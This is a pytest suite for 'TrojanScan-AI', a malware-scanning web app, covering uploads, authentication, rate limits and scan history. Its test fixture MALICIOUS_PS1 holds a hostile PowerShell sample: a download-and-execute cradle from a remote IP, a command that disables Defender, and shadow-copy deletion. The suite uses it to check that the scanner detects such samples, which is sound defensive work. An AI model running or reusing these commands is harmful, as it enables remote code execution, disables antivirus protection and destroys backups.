import hashlib
import os
import subprocess

from tests.conftest import ADMIN, CSRF, login, register, upload
from tests.pe_builder import benign_pe, packed_pe

MALICIOUS_PS1 = (b"powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\n"
                 b"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')\n"
                 b"Set-MpPreference -DisableRealtimeMonitoring $true\nvssadmin delete shadows /all /quiet\n")


def test_health_is_public(client):
    r = client.get("/api/health")
    assert r.status_code == 200 and r.get_json()["status"] == "ok" and r.get_json()["model"] == "ready"


def test_security_headers(client):
    r = client.get("/api/health")
    assert r.headers["X-Content-Type-Options"] == "nosniff" and "frame-ancestors 'none'" in r.headers["Content-Security-Policy"]
    assert r.headers["X-Request-ID"]


def test_frontend_served(client):
    r = client.get("/")
    assert r.status_code == 200 and b"TrojanScan-AI" in r.data
    assert client.get("/static/js/app.js").status_code == 200


def test_scan_requires_authentication(client):
    r = upload(client, "a.exe", benign_pe())
    assert r.status_code == 401 and r.get_json()["code"] == "unauthenticated"
    assert client.get("/api/scans").status_code == 401


def test_csrf_header_required(admin_client):
    r = upload(admin_client, "a.exe", benign_pe(), headers={})
    assert r.status_code == 403 and r.get_json()["code"] == "csrf_failed"


def test_valid_pe_scan_report(admin_client, app):
    data = benign_pe()
    r = upload(admin_client, "hes_agent.exe", data)
    assert r.status_code == 201
    j = r.get_json()
    assert j["id"] == 1 and j["sha256"] == hashlib.sha256(data).hexdigest() and j["file_size"] == len(data)
    assert j["prediction"] in ("SAFE", "SUSPICIOUS", "MALICIOUS") and 0 <= j["risk_score"] <= 100
    assert j["verdict"] and j["reasons"] and j["recommendations"] and j["limitations"] and j["explanation"]
    assert j["model"]["applied"] and j["analysis_mode"] == "pe" and j["detected_format"] == "Windows PE executable"
    assert {"heuristic", "model", "final", "method"} <= set(j["scores"])
    assert j["duration_ms"] > 0 and j["status"] == "completed"
    assert os.listdir(app.config["UPLOAD_DIR"]) == []          # upload deleted after analysis


def test_malicious_script_detected_without_model(admin_client):
    j = upload(admin_client, "sync.ps1", MALICIOUS_PS1).get_json()
    assert j["prediction"] == "MALICIOUS" and j["model"]["status"] == "not_applicable"
    assert {"download_cradle", "defender_tamper", "shadow_copy_delete"} <= {i["code"] for i in j["indicators"]}


def test_packed_pe_is_suspicious(admin_client):
    j = upload(admin_client, "update.exe", packed_pe()).get_json()
    assert j["prediction"] in ("SUSPICIOUS", "MALICIOUS")
    assert "pe_wx_section" in {i["code"] for i in j["indicators"]}


def test_disguised_executable_flagged(admin_client):
    j = upload(admin_client, "notes.txt", benign_pe()).get_json()
    assert j["analysis_mode"] == "pe" and "extension_mismatch" in {i["code"] for i in j["indicators"]}
    assert j["prediction"] != "SAFE"


def test_malformed_pe_handled(admin_client):
    r = upload(admin_client, "broken.exe", b"MZ" + b"\x00" * 500)
    assert r.status_code == 201 and "pe_parse_error" in {i["code"] for i in r.get_json()["indicators"]}


def test_unsupported_type_and_format(admin_client):
    r = upload(admin_client, "photo.jpg", b"\xff\xd8\xff")
    assert r.status_code == 415 and r.get_json()["code"] == "unsupported_type"
    r = upload(admin_client, "installer.exe", b"PK\x03\x04" + b"\x00" * 100)
    assert r.status_code == 415 and r.get_json()["code"] == "unsupported_format"
    assert admin_client.get("/api/stats").get_json()["total"] == 0  # nothing stored for refused files


def test_empty_and_missing_file(admin_client):
    assert upload(admin_client, "empty.exe", b"").get_json()["code"] == "empty_file"
    r = admin_client.post("/api/scan", data={}, headers=CSRF, content_type="multipart/form-data")
    assert r.status_code == 400 and r.get_json()["code"] == "missing_file"


def test_oversized_file_rejected(make_app):
    client = make_app(MAX_UPLOAD_MB=1).test_client()
    register(client, **ADMIN)
    r = upload(client, "big.exe", b"MZ" + b"\x00" * (1024 * 1024 + 10))
    assert r.status_code == 413 and r.get_json()["code"] == "file_too_large"


def test_isolated_worker_path(make_app):
    client = make_app(ISOLATED_WORKER=True).test_client()
    register(client, **ADMIN)
    r = upload(client, "agent.exe", benign_pe())
    assert r.status_code == 201 and r.get_json()["timings"]["isolated_worker"] is True


def test_worker_timeout_returns_error(make_app, monkeypatch):
    client = make_app(ISOLATED_WORKER=True, ANALYSIS_TIMEOUT_SECONDS=1).test_client()
    register(client, **ADMIN)

    def hang(*a, **k):
        raise subprocess.TimeoutExpired(cmd="worker", timeout=1)
    monkeypatch.setattr("backend.analyzer.subprocess.run", hang)
    r = upload(client, "slow.exe", benign_pe())
    assert r.status_code == 422 and r.get_json()["code"] == "analysis_timeout"


def test_model_unavailable_fallback(make_app, tmp_path):
    client = make_app(MODEL_PATH=str(tmp_path / "x.pkl"), MODEL_CARD_PATH=str(tmp_path / "x.json")).test_client()
    register(client, **ADMIN)
    assert client.get("/api/health").get_json()["status"] == "degraded"
    j = upload(client, "agent.exe", benign_pe()).get_json()
    assert j["model"]["applied"] is False and j["scores"]["method"] == "heuristic only"


def test_history_filters_sort_and_pagination(admin_client):
    upload(admin_client, "a_benign.exe", benign_pe())
    upload(admin_client, "b_bad.ps1", MALICIOUS_PS1)
    upload(admin_client, "c_ok.ps1", b"Write-Host 'hello'")
    r = admin_client.get("/api/scans")
    assert r.status_code == 200 and r.headers["X-Total-Count"] == "3" and len(r.get_json()) == 3
    assert [s["filename"] for s in admin_client.get("/api/scans?label=MALICIOUS").get_json()] == ["b_bad.ps1"]
    assert [s["filename"] for s in admin_client.get("/api/scans?risk=high").get_json()] == ["b_bad.ps1"]
    assert len(admin_client.get("/api/scans?q=c_ok").get_json()) == 1
    rows = admin_client.get("/api/scans?sort=risk_score&order=asc").get_json()
    assert rows[0]["risk_score"] <= rows[-1]["risk_score"]
    page = admin_client.get("/api/scans?limit=2&offset=2")
    assert len(page.get_json()) == 1 and page.headers["X-Total-Count"] == "3"
    from datetime import date
    today = date.today().isoformat()
    assert len(admin_client.get(f"/api/scans?date_from={today}&date_to={today}").get_json()) == 3
    assert admin_client.get("/api/scans?date_from=2000-01-01&date_to=2000-01-02").get_json() == []


def test_invalid_query_parameters(admin_client):
    assert admin_client.get("/api/scans?limit=abc").status_code == 400
    assert admin_client.get("/api/scans?date_from=yesterday").status_code == 400
    assert admin_client.get("/api/scans?risk=extreme").status_code == 400
    assert admin_client.get("/api/scans?sort=password_hash;drop").status_code == 200  # whitelisted -> ignored


def test_scan_detail_and_not_found(admin_client):
    sid = upload(admin_client, "a.exe", benign_pe()).get_json()["id"]
    assert admin_client.get(f"/api/scans/{sid}").get_json()["filename"] == "a.exe"
    r = admin_client.get("/api/scans/9999")
    assert r.status_code == 404 and r.get_json()["error"] == "Scan not found"
    assert admin_client.get("/api/does-not-exist").status_code == 404


def test_stats_insights_model_config(admin_client):
    upload(admin_client, "a.exe", benign_pe())
    upload(admin_client, "b.ps1", MALICIOUS_PS1)
    s = admin_client.get("/api/stats?days=7").get_json()
    assert s["total"] == 2 and s["malicious"] == 1 and s["high_risk"] == 1 and len(s["trend"]) == 7
    assert sum(d["MALICIOUS"] + d["SAFE"] + d["SUSPICIOUS"] for d in s["trend"]) == 2 and s["avg_duration_ms"] > 0
    i = admin_client.get("/api/insights").get_json()
    assert any(t["code"] == "shadow_copy_delete" for t in i["top_indicators"]) and i["rules"]
    m = admin_client.get("/api/model").get_json()
    assert m["status"]["status"] == "ready" and m["card"]["metrics"]["accuracy"] > 0.5
    c = admin_client.get("/api/config").get_json()
    assert c["app"] == "TrojanScan-AI" and "exe" in c["supported"]["pe"] and "VT_API_KEY" not in str(c)


def test_viewer_cannot_scan_or_delete(make_app):
    app = make_app(DEFAULT_ROLE="viewer")
    admin = app.test_client()
    register(admin, **ADMIN)
    sid = upload(admin, "a.exe", benign_pe()).get_json()["id"]
    viewer = app.test_client()
    assert register(viewer, "viewer.one", "Viewer-Pass-1").get_json()["user"]["role"] == "viewer"
    assert upload(viewer, "b.exe", benign_pe()).status_code == 403
    assert viewer.get(f"/api/scans/{sid}").status_code == 200
    assert viewer.delete(f"/api/scans/{sid}", headers=CSRF).status_code == 403
    assert admin.delete(f"/api/scans/{sid}", headers=CSRF).status_code == 200
    assert admin.get(f"/api/scans/{sid}").status_code == 404


def test_scan_rate_limit(make_app):
    client = make_app(RATE_LIMIT_SCANS_PER_MINUTE=2).test_client()
    register(client, **ADMIN)
    codes = [upload(client, "a.ps1", b"Write-Host 1").status_code for _ in range(3)]
    assert codes == [201, 201, 429]


def test_login_rate_limit(make_app):
    client = make_app(RATE_LIMIT_LOGIN_PER_MINUTE=3).test_client()
    codes = [login(client, "nobody", "wrong-password1").status_code for _ in range(4)]
    assert codes == [401, 401, 401, 429]
